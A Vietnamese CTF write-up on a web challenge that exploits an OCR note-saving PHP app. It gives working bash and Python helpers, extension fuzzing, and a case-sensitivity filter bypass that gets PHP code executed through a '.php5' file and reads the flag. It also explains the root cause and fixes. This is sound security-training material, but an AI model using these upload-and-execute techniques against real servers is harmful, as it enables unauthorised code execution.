# OCR Note Saver — CTF Write-up

> Mục tiêu bài viết: trình bày lại quá trình phân tích một thử thách Web CTF theo hướng phù hợp để đưa lên blog/portfolio xin intern pentest. Nội dung chỉ áp dụng trong môi trường CTF được cấp quyền.

## 1. Thông tin thử thách

- **Tên challenge:** OCR
- **Category:** Web
- **Điểm:** 425
- **Mô tả:** `An exposed OCR note saver. Draw, recognize, save — and see what a note can become.`
- **Ứng dụng:** OCR Note Saver, một app cho phép vẽ chữ trên canvas, OCR thành text, rồi lưu thành note phía server.

![Challenge card](images/01-challenge-card.png)

Khi truy cập instance, giao diện cho thấy app có 3 bước chính: vẽ text, nhận diện bằng Tesseract, sau đó lưu note trên server.

![OCR Note Saver home](images/02-ocr-note-saver-home.png)

Release notes là hint rất quan trọng:

```text
Hardening update: executable note extensions are blocked,
unsafe-looking tokens are rejected, and stale notes are cleaned automatically.

- Max OCR result size: 2048 chars
- Saved notes expire automatically
- Legacy note compatibility enabled
```

Từ mô tả này có thể suy luận ban đầu:

- App có chức năng ghi file server-side.
- Có cơ chế chặn extension thực thi, nhưng có thể là blacklist chưa đầy đủ.
- Có filter nội dung OCR, nhưng có thể bypass được.
- Từ khóa “legacy note compatibility” gợi ý có hành vi cũ hoặc extension cũ vẫn được hỗ trợ.

## 2. Recon ban đầu

Kiểm tra HTTP header:

```bash
curl -i "$BASE/"
```

Điểm đáng chú ý:

```http
X-Powered-By: PHP/8.2.32
Set-Cookie: PHPSESSID=...
```

![PHP session cookie](images/03-php-session-cookie.png)

Điều này cho biết backend chạy PHP. Nếu ứng dụng cho ghi file vào thư mục public, ta cần kiểm tra liệu file có thể được server xử lý như PHP hay không.

## 3. Phân tích luồng hoạt động của app

HTML phía client cho thấy form OCR gửi một field `image_data` lên `/`:

```html
<form id="ocrForm" method="post" hidden>
  <input type="hidden" name="image_data" id="image_data">
</form>
```

JavaScript lấy canvas chuyển thành base64 PNG rồi submit:

```js
function sendCanvas() {
  document.getElementById('image_data').value = c.toDataURL('image/png');
  document.getElementById('ocrForm').submit();
}
```

Sau khi OCR thành công, server trả về form save:

```html
<input type="hidden" name="save_output" value="1">
<input type="hidden" name="ocr_id" value="...">
<input id="filename" name="filename" value="note.txt">
```

Vậy flow thật sự là:

```text
image_data -> OCR -> ocr_id -> save_output + ocr_id + filename -> saved/<filename>
```

![Attack flow](images/04-attack-flow.svg)

## 4. Tạo ảnh OCR bằng script

Do app chỉ nhận ảnh PNG từ canvas, mình tạo helper bằng Python/Pillow để sinh ảnh chứa text cần OCR:

```python
from PIL import Image, ImageDraw, ImageFont
import base64, io, sys

text = sys.argv[1]
font = ImageFont.truetype('/usr/share/fonts/truetype/dejavu/DejaVuSansMono-Bold.ttf', 46)
W = max(1700, len(text) * 42 + 180)
H = 230

img = Image.new('RGB', (W, H), 'white')
draw = ImageDraw.Draw(img)
draw.text((60, 75), text, fill='black', font=font)

buf = io.BytesIO()
img.save(buf, format='PNG')
print('data:image/png;base64,' + base64.b64encode(buf.getvalue()).decode())
```

Helper submit OCR + save:

```bash
ocr_save2 () {
  local text="$1"
  local fname="$2"
  local safe=$(echo "$fname" | tr -c 'A-Za-z0-9' '_')

  DATA=$(python3 make_img2.py "$text")

  curl -s -i -b cookie.txt -c cookie.txt \
    -X POST "$BASE/" \
    --data-urlencode "image_data=$DATA" \
    | tee "ocr2_$safe.html" >/dev/null

  ID=$(grep -oP 'name="ocr_id" value="\K[^"]+' "ocr2_$safe.html" | head -1)

  curl -s -i -b cookie.txt -c cookie.txt \
    -X POST "$BASE/" \
    --data-urlencode "save_output=1" \
    --data-urlencode "ocr_id=$ID" \
    --data-urlencode "filename=$fname" \
    | tee "save2_$safe.html" >/dev/null

  grep -nEi "saved|error|invalid|blocked|unsafe" "save2_$safe.html"
}
```

## 5. Kiểm tra file saved có public không

Tạo note bình thường:

```bash
ocr_save2 "HELLO123" "test.txt"
curl -i "$BASE/saved/test.txt"
```

Kết quả:

```http
HTTP/1.1 200 OK
Content-Type: text/plain; charset=UTF-8

HELLO123
```

Kết luận: thư mục `/saved/` có thể truy cập trực tiếp từ web.

## 6. Fuzz filename và extension

Test các extension thường gặp:

```bash
for ext in php php3 php4 php5 php7 pht phtml phar shtml cgi pl txt md log inc; do
  echo "===== $ext ====="
  ocr_save2 "HELLO123" "a.$ext" | grep -Ei "Saved as|Executable|Invalid|unsafe|error"
done
```

Kết quả quan trọng:

```text
.php    -> Executable note extensions are not allowed
.phtml  -> Executable note extensions are not allowed
.phar   -> Executable note extensions are not allowed
.cgi    -> Executable note extensions are not allowed
.pl     -> Executable note extensions are not allowed
.inc    -> Executable note extensions are not allowed

.php3   -> Saved
.php4   -> Saved
.php5   -> Saved
.php7   -> Saved
.pht    -> Saved
.shtml  -> Saved
.txt    -> Saved
.md     -> Saved
.log    -> Saved
```

Tiếp tục kiểm tra response khi truy cập từng file:

```bash
curl -i "$BASE/saved/a.php3"
curl -i "$BASE/saved/a.php4"
curl -i "$BASE/saved/a.php5"
curl -i "$BASE/saved/a.php7"
```

Điểm mấu chốt:

```http
GET /saved/a.php5
X-Powered-By: PHP/8.2.32
Content-Type: text/html; charset=UTF-8
```

Trong khi các extension khác đa số bị trả về `text/plain`. Điều này cho thấy `.php5` được PHP engine xử lý.

## 7. Bypass filter nội dung

Thử payload PHP thông thường:

```bash
ocr_save2 "<?php echo 12345; ?>" "poc.txt"
```

Server báo:

```text
The recognized text looks unsafe and was not saved.
```

Tiếp tục thử các biến thể:

```bash
ocr_save2 '<? echo 12345; ?>' 'b4.php5'
curl -i "$BASE/saved/b4.php5"
```

Kết quả trả về:

```text
12345
```

Sau đó phát hiện biến thể viết hoa cũng chạy:

```bash
ocr_save2 "<?PHP echo 12345;?>" "probe.php5"
curl -i "$BASE/saved/probe.php5"
```

Filter chặn `<?php` thường hoặc `<?=`, nhưng không chặn `<?PHP` viết hoa. Đây là lỗi do kiểm tra blacklist phân biệt hoa/thường.

## 8. Vấn đề OCR đọc sai payload

Khi payload dài, OCR có thể đọc sai. Ví dụ payload:

```php
<?PHP readfile('/flag');
```

bị OCR nhận thành:

```php
<?PHP readfile('/flac
```

Điều này gây parse error. Cách xử lý là:

- Dùng font monospace, canvas rộng hơn.
- Dùng payload ngắn nhất có thể.
- Lưu thử vào `.txt` trước để kiểm tra OCR đọc đúng rồi mới lưu vào `.php5`.

Payload ngắn và ổn định hơn:

```php
<?PHP include'/flag' ;?>
```

Kiểm tra OCR trước:

```bash
PAY="<?PHP include'/flag';?>"
ocr_save2 "$PAY" "check.txt"
curl "$BASE/saved/check.txt"
```

OCR nhận ra gần đúng và PHP vẫn hợp lệ:

```php
<?PHP include'/flag' ;?>
```

## 9. Khai thác cuối cùng

Lưu payload vào `.php5`:

```bash
PAY="<?PHP include'/flag';?>"
ocr_save2 "$PAY" "flag.php5"
curl -i "$BASE/saved/flag.php5"
```

Kết quả:

```text
LYKNCTF{f90deb2f56e3452ca98f8ebcd8125576}
```

## 10. Root cause

Lỗ hổng không đến từ OCR trực tiếp, mà đến từ việc kết quả OCR được lưu thành file trong thư mục public.

Các lỗi chính:

1. **User-controlled filename**: người dùng kiểm soát tên file lưu trên server.
2. **Public writable directory**: file được lưu vào `/saved/` và truy cập trực tiếp qua web.
3. **Blacklist extension không đầy đủ**: `.php` bị chặn nhưng `.php5` vẫn được phép.
4. **PHP handler vẫn xử lý `.php5`**: Apache/PHP được cấu hình để execute file `.php5`.
5. **Content filter phân biệt hoa/thường**: chặn `<?php` nhưng không chặn `<?PHP`.
6. **Không tách biệt upload directory khỏi execution**: thư mục lưu note vẫn có khả năng thực thi code.

## 11. Cách vá lỗi

Một số hướng phòng thủ đúng hơn:

- Không bao giờ cho thư mục upload/note có quyền execute script.
- Cấu hình web server để `/saved/` chỉ serve static text, không chạy PHP.
- Dùng allowlist extension thay vì blacklist, ví dụ chỉ cho `.txt`, `.md`, `.log`.
- Đổi tên file server-side, không dùng trực tiếp filename từ user.
- Lưu nội dung vào database hoặc object storage thay vì webroot.
- Nếu bắt buộc lưu file, đặt ngoài document root.
- Content filter không nên là lớp bảo vệ chính; lỗi cấu hình execution mới là nguyên nhân nguy hiểm nhất.

Ví dụ cấu hình Apache an toàn hơn cho thư mục upload:

```apache
<Directory /var/www/html/saved>
    php_admin_flag engine off
    Options -ExecCGI
    RemoveHandler .php .php3 .php4 .php5 .phtml .phar
</Directory>
```

## 12. Bài học pentest rút ra

Khi gặp một chức năng “save file” trong web app, nên kiểm tra theo thứ tự:

```text
1. File được lưu ở đâu?
2. Có truy cập trực tiếp qua URL được không?
3. Filename có do user kiểm soát không?
4. Extension nào được phép?
5. Web server xử lý extension đó như static hay executable?
6. Có content filter không?
7. Filter có phân biệt hoa/thường không?
8. Có legacy extension hoặc legacy compatibility không?
```

Trong bài này, hint “executable note extensions are blocked” không có nghĩa là an toàn. Nó là dấu hiệu để test xem **chặn bằng blacklist hay allowlist**. Khi blacklist thiếu `.php5`, kết hợp với PHP handler, ta biến note bình thường thành file PHP thực thi được.

## 13. Timeline lệnh chính

```bash
# 1. Tạo note thường
ocr_save2 "HELLO123" "test.txt"
curl -i "$BASE/saved/test.txt"

# 2. Fuzz extension
for ext in php php3 php4 php5 php7 pht phtml phar shtml cgi pl txt md log inc; do
  ocr_save2 "HELLO123" "a.$ext"
done

# 3. Xác nhận .php5 được PHP xử lý
curl -i "$BASE/saved/a.php5"

# 4. Test PHP execution
ocr_save2 "<?PHP echo 12345;?>" "probe.php5"
curl -i "$BASE/saved/probe.php5"

# 5. Kiểm tra OCR payload đọc flag
PAY="<?PHP include'/flag';?>"
ocr_save2 "$PAY" "check.txt"
curl "$BASE/saved/check.txt"

# 6. Lấy flag
ocr_save2 "$PAY" "flag.php5"
curl -i "$BASE/saved/flag.php5"
```

## 14. Kết luận

Đây là một challenge web rất hay vì nó không yêu cầu kỹ thuật quá phức tạp, nhưng buộc người làm phải đi đúng tư duy pentest:

- Hiểu chức năng trước khi exploit.
- Không đoán payload ngay từ đầu.
- Kiểm chứng từng giả thuyết bằng curl.
- Fuzz filter theo hướng có mục tiêu.
- Tận dụng hint trong UI để suy luận root cause.

Khai thác cuối cùng là kết quả của chuỗi lỗi nhỏ: ghi file public + extension blacklist thiếu + PHP legacy extension + content filter case-sensitive.
